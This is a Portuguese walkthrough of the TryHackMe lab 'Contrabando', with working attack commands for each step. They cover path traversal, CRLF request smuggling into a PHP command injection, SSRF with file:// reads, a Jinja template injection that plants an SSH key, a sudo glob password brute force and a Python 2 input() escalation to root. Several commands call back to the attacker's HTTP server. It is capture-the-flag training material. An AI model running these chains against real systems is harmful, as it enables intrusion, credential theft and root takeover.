# Contrabando

- Sala: [TryHackMe - Contrabando](https://tryhackme.com/room/contrabando)
- Categoria: exploração web e sistemas
- Técnicas: leitura de arquivo com codificação dupla, divisão de requisição HTTP, injeção de comando em PHP, SSRF, SSTI em Jinja, comparação por padrão glob e `input()` do Python 2.

## Preparação

Inicie somente a **Lab Machine** e conecte a Kali local à VPN do TryHackMe. Aguarde a aplicação web ficar disponível: a sala informa que a VM pode levar até cinco minutos para inicializar. Defina o IP recebido e confira SSH e HTTP:

```bash
export IP='<IP_DA_LAB>'
nmap -Pn -sV -p 22,80 "$IP"
curl -i "http://$IP/"
curl -i "http://$IP/page/"
```

Na instância analisada, a página principal vinha do Apache 2.4.55 e `/page/` respondia pelo Apache 2.4.54/PHP de um contêiner. A resposta de `/page/` mostrava um aviso de `readfile()` em `/var/www/html/index.php`. Cada caminho sob `/page/` é copiado para esse leitor; vários caminhos inexistentes ainda respondem com HTTP 200. Compare o conteúdo, não apenas o código de status, ao enumerar.

## Tarefa 1, pergunta 1 - What is the first flag?

### Leitura do código e acesso ao serviço interno

Teste uma barra codificada duas vezes no caminho. O proxy decodifica uma camada e o leitor PHP recebe a outra. A leitura de `/etc/passwd` confirma a travessia; a aplicação também entrega o código fonte do gerador:

```bash
curl --path-as-is "http://$IP/page/%252fetc%252fpasswd"
curl "http://$IP/page/gen.php"
```

O `gen.php` da VM usa `$_POST['length']` na montagem de um comando `exec()` sem validação. Uma requisição POST direta ao proxy não alcança esse bloco. O cabeçalho da frente e o caminho reescrito indicam outra possibilidade: sequências `%0D%0A` dentro de `/page/` chegam ao servidor de trás como quebras de linha. O [auxiliar de requisição](scripts/contrabando_smuggle.py) envia um POST a `gen.php` dentro dessa requisição e calcula o `Content-Length` a partir dos bytes **decodificados** do formulário. Ele exibe apenas a resposta da primeira requisição; confirme a execução por um retorno separado.

Na máquina que possui o IP da VPN, sirva um diretório temporário por HTTP. Se a Kali estiver em WSL e a VPN estiver no Windows, execute o servidor HTTP no Windows, ligado ao IP do adaptador VPN, com um diretório compartilhado; continue os demais comandos na Kali. Use uma porta alcançável pela Lab Machine:

```bash
export VPN_IP='<IP_LOCAL_DA_VPN>'
mkdir -p ./contrabando-temp
python3 -m http.server 18881 --bind "$VPN_IP" --directory ./contrabando-temp
```

Em outro terminal, envie um comando de teste. O servidor HTTP deve registrar `GET /ping` vindo da Lab Machine, mesmo que responda 404 porque o arquivo não existe:

```bash
python3 scripts/contrabando_smuggle.py "$IP" \
  "length=;curl http://$VPN_IP:18881/ping;"
```

O leitor PHP também aceita URLs HTTP. Obtenha a rota padrão do contêiner, converta o gateway do formato hexadecimal de `/proc/net/route` e abra a aplicação Flask desse host:

```bash
GW_HEX=$(curl --path-as-is -s \
  "http://$IP/page/%252fproc%252fnet%252froute" \
  | awk '$2 == "00000000" { print $3; exit }')
export GATEWAY=$(python3 -c 'import socket,struct,sys; print(socket.inet_ntoa(struct.pack("<I", int(sys.argv[1],16))))' "$GW_HEX")
echo "$GATEWAY"
curl --path-as-is "http://$IP/page/http:%252f%252f$GATEWAY:5000%252f"
```

Na VM analisada, o gateway era `172.18.0.1` e a porta 5000 apresentava um formulário `website_url`. Para conferir a identidade do processo, aproveite o comando já alcançado em `gen.php`: envie um POST ao Flask com uma URL `file://`, grave a resposta em `/tmp` no contêiner e leia esse arquivo pelo mesmo caminho vulnerável. O `/proc/self/status` retornado indicou UID 1000, o usuário `hansolo` do host:

```bash
python3 scripts/contrabando_smuggle.py "$IP" \
  "length=;curl -s -d website_url=file:///proc/self/status http://$GATEWAY:5000/|tee /tmp/contrabando_status;"
curl --path-as-is "http://$IP/page/%252ftmp%252fcontrabando_status"
```

O Flask pode ler o arquivo da primeira flag como esse usuário. Repita o POST com o caminho do arquivo, leia o resultado pelo contêiner e extraia a flag da página retornada:

```bash
python3 scripts/contrabando_smuggle.py "$IP" \
  "length=;curl -s -d website_url=file:///home/hansolo/hansolo_userflag.txt http://$GATEWAY:5000/|tee /tmp/contrabando_userflag;"
curl --path-as-is "http://$IP/page/%252ftmp%252fcontrabando_userflag" \
  | grep -o 'THM{[^}]*}'
```

Envie o valor extraído na primeira pergunta.

Resposta: `THM{Th3...}`

## Tarefa 1, pergunta 2 - What is the second flag?

### Da SSTI à conta do host

O código do serviço Flask usa PycURL para buscar `website_url` e passa o conteúdo recebido a `render_template_string`. Uma página própria contendo uma expressão Jinja é, portanto, avaliada no contexto do usuário `hansolo`. Gere uma chave SSH **temporária** e o arquivo de teste com o [auxiliar de template](scripts/contrabando_template.py). Ele lê somente a chave pública, a codifica em Base64 e prepara a inclusão em `authorized_keys`:

```bash
ssh-keygen -q -t ed25519 -N '' -f ./contrabando_id
python3 scripts/contrabando_template.py \
  --public-key ./contrabando_id.pub \
  --output ./contrabando-temp/tpl
```

Deixe o servidor HTTP da preparação ativo e peça ao Flask para buscar `tpl`. Na VM analisada, o servidor registrou `GET /tpl` e o acesso SSH com a chave funcionou em seguida:

```bash
python3 scripts/contrabando_smuggle.py "$IP" \
  "length=;curl -s -d website_url=http://$VPN_IP:18881/tpl http://$GATEWAY:5000/|tee /tmp/contrabando_ssti;"
curl --path-as-is "http://$IP/page/%252ftmp%252fcontrabando_ssti"
ssh -i ./contrabando_id -o IdentitiesOnly=yes hansolo@"$IP"
```

### Da regra sudo à segunda flag

No SSH do host, `sudo -l` mostra duas regras: execução de `/usr/bin/bash /usr/bin/vault` sem senha e execução de `/usr/bin/python* /opt/generator/app.py` com senha. Leia ambos os programas. Em `vault`, o lado direito da comparação `[[ $content == $user_input ]]` é um **padrão glob**. `*` coincide com todo o segredo; um prefixo seguido de `*` informa se aquele prefixo está correto. O [auxiliar de padrões](scripts/contrabando_vault.py) pesquisa caracteres alfanuméricos por grupos, imprimindo a senha da própria VM:

```bash
sudo -l
cat /usr/bin/vault
cat /opt/generator/app.py
```

Volte ao terminal da Kali e envie o auxiliar pelo SSH, sem guardar a senha em arquivo no host:

```bash
ssh -i ./contrabando_id -o IdentitiesOnly=yes \
  hansolo@"$IP" 'python3 -' < scripts/contrabando_vault.py
```

Entre de novo no SSH. A regra `/usr/bin/python*` também permite `python2`. O gerador usa `input()` para ler as palavras extras; nesse interpretador, a entrada é avaliada como expressão Python. Execute o programa com `sudo`, forneça a **senha recuperada na sua instância**, informe `1` como comprimento e digite a expressão abaixo no último prompt:

```bash
sudo /usr/bin/python2 /opt/generator/app.py
# Enter the desired length of the password: 1
# Any words you want to add to the password?
__import__("os").system("id; cat /root/root.txt")
```

A saída `uid=0(root)` confirma a identidade que leu `/root/root.txt`. Um `TypeError` pode aparecer depois da flag porque `system()` devolve um inteiro e o programa esperava texto. Envie a flag da segunda pergunta. Depois, encerre a Lab Machine, pare o servidor HTTP e exclua os arquivos temporários e a chave SSH local.

Resposta: `THM{All...}`

## Arquivos auxiliares

- [contrabando_smuggle.py](scripts/contrabando_smuggle.py): monta a requisição com CRLF, calcula o tamanho correto do formulário e a envia ao proxy da Lab Machine.
- [contrabando_template.py](scripts/contrabando_template.py): gera a página Jinja com uma chave SSH pública temporária para o usuário da aplicação Flask.
- [contrabando_vault.py](scripts/contrabando_vault.py): usa grupos de caracteres na comparação glob do `vault` para recuperar a senha exigida pela segunda regra `sudo`.
